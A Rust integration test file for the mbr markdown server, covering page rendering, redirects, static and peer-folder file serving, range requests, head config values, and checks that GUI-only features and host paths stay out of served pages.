//! Integration tests for the mbr server.

mod common;

use common::{TestRepo, assert_html_contains, assert_html_not_contains, find_available_port};
use std::collections::HashMap;
use std::path::PathBuf;
use std::time::Duration;

/// Create a test ServerConfig with sensible defaults for integration tests.
fn test_server_config(port: u16, root_dir: PathBuf) -> mbr::server::ServerConfig {
    mbr::server::ServerConfig {
        ip: [127, 0, 0, 1],
        port,
        base_dir: root_dir,
        static_folder: "static".to_string(),
        markdown_extensions: vec!["md".to_string()],
        ignore_dirs: vec!["target".to_string(), "node_modules".to_string()],
        ignore_globs: vec!["*.log".to_string()],
        explicit_hidden_dirs: Vec::new(),
        symlink_mounts: true,
        watcher_ignore_dirs: vec![
            ".direnv".to_string(),
            ".git".to_string(),
            "result".to_string(),
            "target".to_string(),
            "build".to_string(),
        ],
        index_file: "index.md".to_string(),
        oembed_timeout_ms: 100,
        oembed_cache_size: 2 * 1024 * 1024,
        #[cfg(feature = "media-metadata")]
        media_cache_size: 64 * 1024 * 1024,
        template_folder: None,
        sort: mbr::config::default_sort_config(),
        gui_mode: false,
        theme: "default".to_string(),
        log_filter: None,
        link_tracking: true,
        relationship_tracking: true,
        relationship_types: mbr::config::default_relationship_types(),
        tag_sources: mbr::config::default_tag_sources(),
        sidebar_style: "panel".to_string(),
        sidebar_max_items: 100,
        graph_depth: 2,
        flashcards_concentric_threshold: 0.7,
        flashcards_progress_indicators: true,
        slides: mbr::slides::SlideSettings::default(),
        calendar: mbr::calendar::CalendarConfig::default(),
        title_prefix: String::new(),
        title_suffix: String::new(),
        mark_incomplete: true,
        incomplete_markers: mbr::config::default_incomplete_markers(),
        tasks_enabled: true,
        review_enabled: true,
        tasks_stamp_done: true,
        tasks_default_include: mbr::task_query::IncludeFilter::Tasks,
        tasks_ignore_globs: Vec::new(),
        edit_enabled: false,
        edit_require_token_on_loopback: false,
        edit_token_hash: None,
        upload_max_bytes: 25 * 1024 * 1024,
        template_output_max_bytes: mbr::template_guard::DEFAULT_TEMPLATE_OUTPUT_MAX_BYTES,
        #[cfg(feature = "media-metadata")]
        transcode_enabled: false,
        embedded: None,
        config_problem: None,
        extra_head_html: None,
        theme_vars: std::collections::BTreeMap::new(),
        content_security_policy: Default::default(),
        raw_html: Default::default(),
        claimed_languages: Vec::new(),
        collapsed_fences: mbr::fences::default_collapsed_fences(),
        collapsed_regions: mbr::fences::default_collapsed_regions(),
        page_shortcuts: true,
        report_updates: Default::default(),
        page_templates_disabled_for: Vec::new(),
    }
}

/// Helper to start a test server and make requests.
struct TestServer {
    port: u16,
    client: reqwest::Client,
    _handle: tokio::task::JoinHandle<()>,
}

impl TestServer {
    async fn start(repo: &TestRepo) -> Self {
        let port = find_available_port();
        let root_dir = repo.path().to_path_buf();

        let handle = tokio::spawn(async move {
            let config = test_server_config(port, root_dir);
            let server = mbr::server::Server::init(config).expect("Failed to initialize server");

            // Start server (will run until task is dropped)
            server.start().await.expect("test server failed to start");
        });

        // Give server time to start
        tokio::time::sleep(Duration::from_millis(100)).await;

        let client = mbr::http_client(Duration::from_secs(5));

        Self {
            port,
            client,
            _handle: handle,
        }
    }

    async fn start_with_config_fn(
        repo: &TestRepo,
        config_fn: impl FnOnce(&mut mbr::server::ServerConfig) + Send + 'static,
    ) -> Self {
        Self::start_at_path_with(repo.path().to_path_buf(), config_fn).await
    }

    /// Starts a server rooted at an arbitrary on-disk path (used for the
    /// committed genealogy fixture), applying an optional config tweak.
    async fn start_at_path_with(
        root_dir: PathBuf,
        config_fn: impl FnOnce(&mut mbr::server::ServerConfig) + Send + 'static,
    ) -> Self {
        let port = find_available_port();

        let handle = tokio::spawn(async move {
            let mut config = test_server_config(port, root_dir);
            config_fn(&mut config);
            let server = mbr::server::Server::init(config).expect("Failed to initialize server");
            server.start().await.expect("test server failed to start");
        });

        tokio::time::sleep(Duration::from_millis(100)).await;

        let client = mbr::http_client(Duration::from_secs(5));

        Self {
            port,
            client,
            _handle: handle,
        }
    }

    /// Starts a server rooted at an arbitrary on-disk path with default config.
    async fn start_at_path(root_dir: PathBuf) -> Self {
        Self::start_at_path_with(root_dir, |_| {}).await
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{}", self.port, path)
    }

    async fn get(&self, path: &str) -> reqwest::Response {
        self.client
            .get(self.url(path))
            .send()
            .await
            .expect("Request failed")
    }

    async fn get_text(&self, path: &str) -> String {
        self.get(path)
            .await
            .text()
            .await
            .expect("Failed to get response text")
    }

    /// Issues a request **without** following redirects, so a test can assert
    /// on the 301 itself. The shared client follows redirects by default (as a
    /// browser does), which is exactly what hides a canonicalization bug.
    async fn get_no_redirect(&self, path: &str) -> reqwest::Response {
        mbr::http_client_builder()
            .timeout(Duration::from_secs(5))
            .redirect(reqwest::redirect::Policy::none())
            .build()
            .expect("client")
            .get(self.url(path))
            .send()
            .await
            .expect("Request failed")
    }

    async fn post_json(&self, path: &str, body: &str) -> reqwest::Response {
        self.client
            .post(self.url(path))
            .header("Content-Type", "application/json")
            .body(body.to_string())
            .send()
            .await
            .expect("Request failed")
    }

    /// Wait for the background repo scan to complete.
    ///
    /// The `/.mbr/site.json` endpoint blocks until the scan is finished,
    /// so fetching it serves as a reliable synchronization point.
    async fn wait_for_scan(&self) {
        let _ = self.get("/.mbr/site.json").await;
    }

    /// The text of `/.mbr/media.json` once media population has finished.
    ///
    /// The endpoint answers as soon as the scan is done, with
    /// `"populated": false` while the deferred passes (static folder, basic
    /// and media metadata) run — so poll the way the media browser does.
    async fn populated_media_text(&self) -> String {
        let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
        loop {
            let text = self.get_text("/.mbr/media.json").await;
            let json: serde_json::Value = serde_json::from_str(&text).expect("media.json");
            if json["populated"] == serde_json::Value::Bool(true) {
                return text;
            }
            assert!(
                tokio::time::Instant::now() < deadline,
                "media.json never reported populated: {text}"
            );
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    }

    /// `/.mbr/media.json` once populated, parsed.
    async fn populated_media_json(&self) -> serde_json::Value {
        serde_json::from_str(&self.populated_media_text().await).expect("media.json")
    }
}

#[tokio::test]
async fn test_serve_markdown_file() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello World\n\nThis is a test.");

    let server = TestServer::start(&repo).await;
    let response = server.get("/readme/").await;

    assert_eq!(response.status(), 200);

    let html = response.text().await.unwrap();
    assert_html_contains(
        &html,
        "<h1 data-mbr-line=\"1\" id=\"hello-world\">Hello World</h1>",
    );
    assert_html_contains(&html, "This is a test.");
}

#[tokio::test]
async fn test_raw_html_relative_urls_resolve_like_markdown() {
    // Regression: a root README's raw `<img src="docs/...">` is served at
    // `/README/`, so it needs the same `../` a markdown image gets, or the
    // browser asks for `/README/docs/...`.
    let repo = TestRepo::new();
    repo.create_markdown(
        "README.md",
        concat!(
            "<p align=\"center\">\n    <img src=\"docs/images/hero.png\" width=\"900\" alt=\"hero\">\n</p>\n\n",
            "<picture>\n",
            "  <source media=\"(prefers-color-scheme: dark)\" srcset=\"docs/images/hero-dark.png 1x, docs/images/hero-dark@2x.png 2x\">\n",
            "  <img src=\"docs/images/hero.png\" alt=\"pic\">\n",
            "</picture>\n\n",
            "![md](docs/images/hero.png)\n",
        ),
    );

    let server = TestServer::start(&repo).await;
    let response = server.get("/README/").await;
    assert_eq!(response.status(), 200);

    let html = response.text().await.unwrap();
    assert_html_contains(
        &html,
        r#"<img src="../docs/images/hero.png" width="900" alt="hero">"#,
    );
    assert_html_contains(&html, r#"src="../docs/images/hero.png" alt="md""#);
    // A `<picture>`'s dark-mode `<source srcset>`: every candidate URL gets
    // the same `../`, descriptors kept.
    assert_html_contains(
        &html,
        r#"srcset="../docs/images/hero-dark.png 1x, ../docs/images/hero-dark@2x.png 2x""#,
    );
    assert_html_contains(&html, r#"<img src="../docs/images/hero.png" alt="pic">"#);
}

/// A server with the default `markdown_extensions` (`md`, `markdown`).
async fn default_extensions_server(repo: &TestRepo) -> TestServer {
    TestServer::start_with_config_fn(repo, |config| {
        config.markdown_extensions = mbr::Config::default().markdown_extensions;
    })
    .await
}

/// `.markdown` notes are rendered by default at their trailing-slash URL, and
/// the extension-bearing spelling redirects there.
#[tokio::test]
async fn test_serve_markdown_extension_note() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.markdown", "# Guide\n\nBody text.");

    let server = default_extensions_server(&repo).await;
    let response = server.get("/docs/guide/").await;
    assert_eq!(response.status(), 200);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "id=\"guide\">Guide</h1>");
    assert_html_contains(&html, "Body text.");

    for spelling in ["/docs/guide.markdown", "/docs/guide"] {
        let response = server.get_no_redirect(spelling).await;
        assert_eq!(response.status(), 301, "{spelling}");
        assert_eq!(
            response.headers().get("location").unwrap(),
            "/docs/guide/",
            "{spelling}"
        );
    }

    server.wait_for_scan().await;
    let site: serde_json::Value = server.get("/.mbr/site.json").await.json().await.unwrap();
    let urls: Vec<&str> = site["markdown_files"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|file| file["url_path"].as_str())
        .collect();
    assert_eq!(urls, ["/docs/guide/"]);
}

/// `foo.md` and `foo.markdown` share `/foo/`: the `.md` note is served and
/// is the only one indexed; the `.markdown` spelling redirects to it.
#[tokio::test]
async fn test_same_url_siblings_serve_md() {
    let repo = TestRepo::new();
    repo.create_markdown("foo.md", "# From md");
    repo.create_markdown("foo.markdown", "# From markdown");

    let server = default_extensions_server(&repo).await;
    let html = server.get_text("/foo/").await;
    assert_html_contains(&html, "From md");
    assert!(!html.contains("From markdown"), "{html}");

    let response = server.get_no_redirect("/foo.markdown").await;
    assert_eq!(response.status(), 301);
    assert_eq!(response.headers().get("location").unwrap(), "/foo/");

    server.wait_for_scan().await;
    let site: serde_json::Value = server.get("/.mbr/site.json").await.json().await.unwrap();
    let raw_paths: Vec<&str> = site["markdown_files"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|file| file["raw_path"].as_str())
        .collect();
    assert_eq!(raw_paths, ["foo.md"]);
}

#[tokio::test]
async fn test_serve_markdown_file_with_dotted_name() {
    // Regression: a markdown file whose name contains a period is served at a
    // canonical URL that strips only the final extension (e.g.
    // `patrick-walsh-b.2010-03-03.md` -> `/patrick-walsh-b.2010-03-03/`). It must
    // resolve rather than 404.
    let repo = TestRepo::new();
    repo.create_markdown(
        "patrick-walsh-b.2010-03-03.md",
        "# Patrick Walsh\n\nBorn 2010.",
    );

    let server = TestServer::start(&repo).await;
    let response = server.get("/patrick-walsh-b.2010-03-03/").await;

    assert_eq!(response.status(), 200);

    let html = response.text().await.unwrap();
    assert_html_contains(&html, "Patrick Walsh");
    assert_html_contains(&html, "Born 2010.");
}

#[tokio::test]
async fn test_head_config_includes_graph_depth() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello\n\nBody.");

    // Default config surfaces graphDepth: 2 in the __MBR_CONFIG__ head script.
    let server = TestServer::start(&repo).await;
    let html = server.get_text("/readme/").await;
    assert_html_contains(&html, "\"graphDepth\": 2");

    // A graph_depth override flows through to the template.
    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.graph_depth = 4;
    })
    .await;
    let html = server.get_text("/readme/").await;
    assert_html_contains(&html, "\"graphDepth\": 4");
}

/// Both flashcard options reach the deck and the reading chunk only through
/// `__MBR_CONFIG__`; the trigger reads them there and hands them on.
#[tokio::test]
async fn test_head_config_includes_flashcard_options() {
    let repo = TestRepo::new();
    repo.create_markdown("deck.md", "---\ntype: flashcard\n---\n# Deck\n\nQ\n: A\n");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/deck/").await;
    assert_html_contains(&html, "\"flashcardsConcentricThreshold\": 0.7,");
    assert_html_contains(&html, "\"flashcardsProgressIndicators\": true,");

    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.flashcards_concentric_threshold = 0.85;
        c.flashcards_progress_indicators = false;
    })
    .await;
    let html = server.get_text("/deck/").await;
    assert_html_contains(&html, "\"flashcardsConcentricThreshold\": 0.85,");
    assert_html_contains(&html, "\"flashcardsProgressIndicators\": false,");
}

/// Deck settings reach `<mbr-slides>` only through `__MBR_CONFIG__`: the
/// repository's `[slides]` table as `slides`, the note's own `slides:` map as
/// `slidesPage`, its background already resolved against the note.
#[tokio::test]
async fn test_head_config_includes_slide_settings() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "talks/deck.md",
        "---\ntype: slides\nslides:\n  transition: zoom\n  slide_number: true\n  \
         background_image: img/bg.png\n---\n\n# One\n\n---\n\n# Two\n",
    );
    repo.create_markdown("plain.md", "# Plain\n");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/plain/").await;
    assert_html_contains(&html, "\"slides\": {},");
    assert_html_contains(&html, "\"slidesPage\": {},");

    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.slides.transition = Some(mbr::slides::Transition::Fade);
        c.slides.background_image = Some("images/default.jpg".to_string());
    })
    .await;
    let html = server.get_text("/talks/deck/").await;
    assert_html_contains(
        &html,
        r#""slides": {"transition":"fade","background_image":"/images/default.jpg"},"#,
    );
    // `/talks/deck/` is one level below `talks/`, so the note-relative
    // `img/bg.png` (= `/talks/img/bg.png`) becomes `../img/bg.png`.
    assert_html_contains(
        &html,
        r#""slidesPage": {"transition":"zoom","slide_number":true,"background_image":"../img/bg.png"},"#,
    );
}

/// An ignored `slides:` entry and a missing default background are page
/// problems, listed in `errors.json`; the page itself still renders.
#[tokio::test]
async fn test_errors_json_reports_slide_setting_problems_and_missing_background() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "talks/deck.md",
        "---\ntype: slides\nslides:\n  transition: spin\n  background_image: img/gone.png\n---\n\n# One\n",
    );
    repo.create_markdown(
        "talks/ok.md",
        "---\ntype: slides\nslides:\n  background_image: img/bg.png\n---\n\n# One\n",
    );
    repo.create_static_file("talks/img/bg.png", b"png");

    let server = TestServer::start(&repo).await;
    assert_eq!(server.get("/talks/deck/").await.status(), 200);
    let json = get_json(&server, "/talks/deck/errors.json").await;
    let errors = json["errors"].as_array().unwrap();
    assert!(
        errors.iter().any(|e| e["type"] == "slide_setting_problem"
            && e["field"] == "slides.transition"
            && e["message"].as_str().unwrap().contains("spin")),
        "expected slide_setting_problem in {errors:?}"
    );
    assert!(
        errors.iter().any(|e| e["type"] == "broken_media_reference"
            && e["kind"] == "image"
            && e["src"] == "../img/gone.png"),
        "expected the missing background in {errors:?}"
    );

    let json = get_json(&server, "/talks/ok/errors.json").await;
    assert!(
        json["errors"].as_array().unwrap().is_empty(),
        "an existing background is not a problem: {json}"
    );
}

/// The task panel's Show default is a per-repo config option, and the only way
/// it reaches the panel is this key: the panel is recreated on every open and
/// reads `window.__MBR_CONFIG__` through the trigger, never the query endpoint.
#[tokio::test]
async fn test_head_config_includes_tasks_default_include() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello\n\n- [ ] a task");

    // Default config: checkboxes only, narrower than the wire default of `all`.
    let server = TestServer::start(&repo).await;
    let html = server.get_text("/readme/").await;
    assert_html_contains(&html, r#""tasksDefaultInclude": "tasks""#);

    // Each configured value flows through verbatim.
    for include in [
        mbr::task_query::IncludeFilter::All,
        mbr::task_query::IncludeFilter::Markers,
    ] {
        let server = TestServer::start_with_config_fn(&repo, move |c| {
            c.tasks_default_include = include;
        })
        .await;
        let html = server.get_text("/readme/").await;
        let expected = serde_json::to_string(&include).expect("IncludeFilter serializes");
        assert_html_contains(&html, &format!("\"tasksDefaultInclude\": {expected}"));
    }
}

#[tokio::test]
async fn test_gui_mode_emits_find_bar() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello\n\nBody.");

    // Plain server mode: the browser has its own find, so the bar must not ship.
    let server = TestServer::start(&repo).await;
    let html = server.get_text("/readme/").await;
    assert_html_not_contains(&html, "<mbr-find-bar>");
    assert_html_contains(&html, "\"guiMode\": false");

    // GUI mode: the bar ships, because the webview has no find of its own.
    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.gui_mode = true;
    })
    .await;
    let html = server.get_text("/readme/").await;
    assert_html_contains(&html, "<mbr-find-bar></mbr-find-bar>");
    // The element and window.__MBR_CONFIG__.guiMode come from the same Tera
    // variable; asserting both together keeps them from drifting apart.
    assert_html_contains(&html, "\"guiMode\": true");
}

/// The info panel's absolute file location is a GUI-only value: a served page
/// must never tell its readers where the repository lives on the host.
#[tokio::test]
async fn test_file_location_is_gui_only() {
    let repo = TestRepo::new();
    repo.create_markdown("notes/readme.md", "# Hello\n\nBody.");
    let canonical_root = repo.path().canonicalize().expect("root canonicalizes");
    let root_text = mbr::outside_link::display_path(&canonical_root);
    // As the script payload spells it (JSON-escaped, e.g. Windows' `\`).
    let root_json = serde_json::to_string(&root_text).expect("serializes");
    let root_in_script = root_json.trim_matches('"');

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/notes/readme/").await;
    assert_html_contains(&html, "\"fileLocation\": null");
    assert_html_not_contains(&html, root_in_script);

    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.gui_mode = true;
    })
    .await;
    let html = server.get_text("/notes/readme/").await;
    let expected = serde_json::json!({
        "path": mbr::outside_link::display_path(&canonical_root.join("notes").join("readme.md")),
        "reveal": mbr::server::REVEAL_IN_FILE_MANAGER,
    });
    let line = html
        .lines()
        .find_map(|line| line.trim().strip_prefix("\"fileLocation\": "))
        .expect("fileLocation in the head script")
        .trim_end_matches(',');
    let location: serde_json::Value = serde_json::from_str(line).expect("valid JSON");
    assert_eq!(location, expected);
}

#[tokio::test]
async fn test_server_mode_omits_the_external_link_handler() {
    // `<mbr-link-enhancement>` asks the *host process* to launch applications.
    // That is a GUI-only capability by design: a machine merely serving markdown
    // must never be induced to start programs on its host, and a real browser
    // already opens external links itself. A markdown page is exactly the kind
    // of page whose content mbr does not control, so the element must not be on
    // it in server mode.
    //
    // `_display_enhancements.html` used to mount this UNGATED on every markdown
    // page, which is what this test pins shut. The Rust launcher fails closed
    // regardless (see `external_open::open_external`), but the page should not
    // even carry the click listener.
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello\n\n[out](https://example.com/)");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/readme/").await;
    assert_html_not_contains(&html, "mbr-link-enhancement");

    // GUI mode: exactly one mount, from the `{% if gui_mode %}` gate in
    // _footer.html. Two would be harmless (addEventListener dedups) but would
    // mean the ungated copy came back.
    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.gui_mode = true;
    })
    .await;
    let html = server.get_text("/readme/").await;
    assert_eq!(
        html.matches("<mbr-link-enhancement>").count(),
        1,
        "GUI mode should mount the external-link handler exactly once: {html}"
    );
}

#[tokio::test]
async fn test_server_marks_incomplete_blocks_by_default() {
    // Server/GUI default for mark_incomplete is true; rendered HTML should
    // wrap blocks starting with TK/TODO/FIXME/XXX in an mbr-incomplete span.
    let repo = TestRepo::new();
    repo.create_markdown("drafts.md", "# Drafts\n\nTK rewrite this paragraph.");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/drafts/").await;
    assert!(
        html.contains(r#"<span class="mbr-incomplete""#),
        "Server should highlight TK paragraph by default: {html}"
    );
    // The wrapper doubles as the deep-link target the task browser points at;
    // `TK rewrite this paragraph.` is on line 3 of the fixture.
    assert!(
        html.contains(r#"id="mbr-marker-3""#),
        "Server should anchor the marker to its source line: {html}"
    );
}

#[tokio::test]
async fn test_server_no_incomplete_spans_when_disabled() {
    // When the user disables mark_incomplete, the spans must not appear.
    let repo = TestRepo::new();
    repo.create_markdown("drafts.md", "# Drafts\n\nTK rewrite this paragraph.");

    let server = TestServer::start_with_config_fn(&repo, |c| c.mark_incomplete = false).await;
    let html = server.get_text("/drafts/").await;
    assert!(
        !html.contains("mbr-incomplete"),
        "Server should not emit spans when mark_incomplete=false: {html}"
    );
}

// NOTE: Root path "/" is handled by a placeholder home_page() function.
// This test verifies index.md works in subdirectories instead.
// TODO: Update when home_page() is implemented to handle index.md
#[tokio::test]
async fn test_serve_index_at_subdirectory() {
    let repo = TestRepo::new();
    repo.create_dir("home");
    repo.create_markdown("home/index.md", "# Home Page");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/home/").await;

    assert_html_contains(
        &html,
        "<h1 data-mbr-line=\"1\" id=\"home-page\">Home Page</h1>",
    );
}

#[tokio::test]
async fn test_serve_directory_index() {
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_markdown("docs/index.md", "# Documentation");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/docs/").await;

    assert_html_contains(
        &html,
        "<h1 data-mbr-line=\"1\" id=\"documentation\">Documentation</h1>",
    );
}

#[tokio::test]
async fn test_serve_nested_markdown() {
    let repo = TestRepo::new();
    repo.create_markdown("blog/posts/first.md", "# First Post\n\nContent.");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/blog/posts/first/").await;

    assert_html_contains(
        &html,
        "<h1 data-mbr-line=\"1\" id=\"first-post\">First Post</h1>",
    );
}

#[tokio::test]
async fn test_directory_listing() {
    let repo = TestRepo::new();
    repo.create_dir("articles");
    repo.create_markdown("articles/one.md", "# Article One");
    repo.create_markdown("articles/two.md", "# Article Two");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/articles/").await;

    // Should show a directory listing with links to both articles
    assert_html_contains(&html, "one");
    assert_html_contains(&html, "two");
}

/// Subfolder names in the order a listing page renders them.
fn listed_subdirs(html: &str) -> Vec<String> {
    html.split("<h2>Folders</h2>")
        .nth(1)
        .and_then(|s| s.split("</section>").next())
        .unwrap_or_default()
        .split("<strong>")
        .skip(1)
        .filter_map(|s| s.split("</strong>").next())
        .map(str::to_string)
        .collect()
}

/// Section pages list subfolders in the sidebar's order — the index note's
/// title, else the folder name, case-insensitively — not in byte order (which
/// put every capitalized folder first) or whatever a hash set yielded.
#[tokio::test]
async fn test_directory_listing_sorts_subfolders_like_the_sidebar() {
    let repo = TestRepo::new();
    for (path, body) in [
        ("lib/zoo/index.md", "---\ntitle: Aardvarks\n---\n"),
        ("lib/zoo/y.md", "# y"),
        ("lib/beta/x.md", "# x"),
        ("lib/Alpha/x.md", "# x"),
        ("lib/Gamma/x.md", "# x"),
        ("lib/delta/x.md", "# x"),
    ] {
        repo.create_markdown(path, body);
    }

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let first = listed_subdirs(&server.get_text("/lib/").await);
    assert_eq!(first, ["zoo", "Alpha", "beta", "delta", "Gamma"]);
    // Memoized and deterministic.
    assert_eq!(listed_subdirs(&server.get_text("/lib/").await), first);
}

#[tokio::test]
async fn test_static_file_serving() {
    let repo = TestRepo::new();
    repo.create_static_file("image.txt", b"Hello from static file");

    let server = TestServer::start(&repo).await;
    let response = server.get("/image.txt").await;

    assert_eq!(response.status(), 200);
    let text = response.text().await.unwrap();
    assert_eq!(text, "Hello from static file");
}

/// Byte ranges on a file served from disk (`ServeFile`): the closed, open-ended
/// and suffix forms a `<video>` element seeks with, and `416` for one that
/// cannot be satisfied or does not parse. The vault-streamed path
/// (`mbr_server`'s `vault_body`) is held to the same answers.
#[tokio::test]
async fn test_static_file_range_requests() {
    let repo = TestRepo::new();
    let bytes: Vec<u8> = (0..=255u8).cycle().take(1000).collect();
    repo.create_static_file("clip.mp4", &bytes);
    let server = TestServer::start(&repo).await;
    let ranged = |range: &'static str| {
        server
            .client
            .get(server.url("/clip.mp4"))
            .header("Range", range)
            .send()
    };

    let whole = server.get("/clip.mp4").await;
    assert_eq!(whole.status(), 200);
    assert_eq!(whole.headers()["accept-ranges"], "bytes");

    let first = ranged("bytes=0-99").await.unwrap();
    assert_eq!(first.status(), 206);
    assert_eq!(first.headers()["content-range"], "bytes 0-99/1000");
    assert_eq!(first.bytes().await.unwrap().as_ref(), &bytes[..100]);

    let open = ranged("bytes=900-").await.unwrap();
    assert_eq!(open.status(), 206);
    assert_eq!(open.headers()["content-range"], "bytes 900-999/1000");
    assert_eq!(open.bytes().await.unwrap().as_ref(), &bytes[900..]);

    let suffix = ranged("bytes=-10").await.unwrap();
    assert_eq!(suffix.status(), 206);
    assert_eq!(suffix.headers()["content-range"], "bytes 990-999/1000");
    assert_eq!(suffix.bytes().await.unwrap().as_ref(), &bytes[990..]);

    for bad in ["bytes=1000-", "bytes=abc"] {
        let refused = ranged(bad).await.unwrap();
        assert_eq!(refused.status(), 416, "{bad}");
        assert_eq!(refused.headers()["content-range"], "bytes */1000");
    }
}

// ============================================================================
// Static Folder Serving Tests
// ============================================================================

#[tokio::test]
async fn test_static_folder_file_serving() {
    // Create temp repo with static folder structure
    let repo = TestRepo::new();
    repo.create_dir("static/images");
    repo.create_static_file("static/images/test.png", b"PNG data");

    let server = TestServer::start(&repo).await;

    // Request /images/test.png should find static/images/test.png
    let response = server.get("/images/test.png").await;

    assert_eq!(response.status(), 200);
    let bytes = response.bytes().await.unwrap();
    assert_eq!(bytes.as_ref(), b"PNG data");
}

#[tokio::test]
async fn test_static_folder_nested_path_serving() {
    // Test deeply nested paths through actual HTTP requests
    let repo = TestRepo::new();
    repo.create_dir("static/images/blog/2024");
    repo.create_static_file("static/images/blog/2024/photo.jpg", b"JPEG");

    let server = TestServer::start(&repo).await;

    let response = server.get("/images/blog/2024/photo.jpg").await;

    assert_eq!(response.status(), 200);
    let bytes = response.bytes().await.unwrap();
    assert_eq!(bytes.as_ref(), b"JPEG");
}

#[tokio::test]
async fn test_static_folder_deeply_nested_path() {
    // Test 5+ levels of nesting through HTTP
    let repo = TestRepo::new();
    repo.create_dir("static/a/b/c/d/e");
    repo.create_static_file("static/a/b/c/d/e/deep.txt", b"deep content");

    let server = TestServer::start(&repo).await;

    let response = server.get("/a/b/c/d/e/deep.txt").await;

    assert_eq!(response.status(), 200);
    let bytes = response.bytes().await.unwrap();
    assert_eq!(bytes.as_ref(), b"deep content");
}

#[tokio::test]
async fn test_static_folder_precedence_base_dir_wins() {
    // When file exists in BOTH base_dir and static folder, base_dir should win
    let repo = TestRepo::new();
    repo.create_static_file("image.png", b"from base_dir");
    repo.create_dir("static");
    repo.create_static_file("static/image.png", b"from static folder");

    let server = TestServer::start(&repo).await;

    let response = server.get("/image.png").await;

    assert_eq!(response.status(), 200);
    let bytes = response.bytes().await.unwrap();
    assert_eq!(
        bytes.as_ref(),
        b"from base_dir",
        "Should serve file from base_dir, not static folder"
    );
}

#[tokio::test]
async fn test_static_folder_fallback_when_not_in_base() {
    // When file ONLY exists in static folder, it should be served
    let repo = TestRepo::new();
    // Note: NOT creating base_dir/images/
    repo.create_dir("static/images");
    repo.create_static_file("static/images/only-here.png", b"static only");

    let server = TestServer::start(&repo).await;

    let response = server.get("/images/only-here.png").await;

    assert_eq!(response.status(), 200);
    let bytes = response.bytes().await.unwrap();
    assert_eq!(bytes.as_ref(), b"static only");
}

#[tokio::test]
async fn test_static_folder_with_spaces_in_path() {
    // Test URL-encoded spaces in static folder paths
    let repo = TestRepo::new();
    repo.create_dir("static/my images");
    repo.create_static_file("static/my images/photo file.jpg", b"spaced content");

    let server = TestServer::start(&repo).await;

    // URL-encoded spaces
    let response = server.get("/my%20images/photo%20file.jpg").await;

    assert_eq!(response.status(), 200);
    let bytes = response.bytes().await.unwrap();
    assert_eq!(bytes.as_ref(), b"spaced content");
}

/// End-to-end cover for the `repo/content` + `repo/static` layout: the markdown
/// root holds `.mbr/`, and the assets live in a *peer* directory named as
/// `static_folder = "../static"`.
///
/// Regression. Tightening `static_folder` to "no `..` ever" made this layout
/// fail to boot at all, which surfaced to the user as "video media doesn't seem
/// to play in gui mode". The range request is the interesting half: that is how
/// a webview actually streams video, and it goes down the same static-overlay
/// resolution path as a plain GET.
#[tokio::test]
async fn test_peer_static_folder_serves_assets_and_ranges() {
    let project = tempfile::tempdir().unwrap();
    let content = project.path().join("content");
    std::fs::create_dir_all(content.join(".mbr")).unwrap();
    std::fs::write(content.join("readme.md"), "# Peer layout").unwrap();

    let videos = project.path().join("static/videos");
    std::fs::create_dir_all(&videos).unwrap();
    let video_bytes: &[u8] = b"\x00\x00\x00\x20ftypisom fake mp4 payload";
    std::fs::write(videos.join("demo.mp4"), video_bytes).unwrap();
    std::fs::write(project.path().join("static/pic.png"), b"PNG bytes").unwrap();
    std::fs::write(project.path().join("secret.txt"), b"not servable").unwrap();

    let server = TestServer::start_at_path_with(content, |config| {
        config.static_folder = "../static".to_string();
    })
    .await;

    let response = server.get("/videos/demo.mp4").await;
    assert_eq!(
        response.status(),
        200,
        "a video in a peer static folder must be served"
    );
    assert_eq!(response.bytes().await.unwrap().as_ref(), video_bytes);

    let response = server.get("/pic.png").await;
    assert_eq!(response.status(), 200);
    assert_eq!(response.bytes().await.unwrap().as_ref(), b"PNG bytes");

    let response = server
        .client
        .get(server.url("/videos/demo.mp4"))
        .header("Range", "bytes=0-3")
        .send()
        .await
        .expect("range request failed");
    assert_eq!(
        response.status(),
        206,
        "a peer static folder must support the range requests a webview streams with"
    );
    assert_eq!(response.bytes().await.unwrap().as_ref(), &video_bytes[0..4]);

    assert_eq!(server.get("/").await.status(), 200);

    // Containment still holds: widening the overlay to a peer did not widen it
    // to the peer's *parent*. `project/secret.txt` sits next to both `content`
    // and `static`, so it is under neither served root and must 404. Asserted
    // with a plain name rather than a `..` path on purpose — reqwest normalizes
    // `..` (and `%2e%2e`) out of the URL before it is ever sent, so a `..`
    // assertion here would pass without testing anything. Request-path traversal
    // is covered directly in `path_resolver`'s unit tests.
    assert_eq!(
        server.get("/secret.txt").await.status(),
        404,
        "a file beside the peer static folder must not be served"
    );
}

/// The same layout two levels up, which is what a framework that owns the
/// directory structure forces: SvelteKit serves a route from its filesystem
/// path, so the markdown root has to be `<project>/src/routes`, while the
/// assets it serves at the site root live in `<project>/static`.
#[tokio::test]
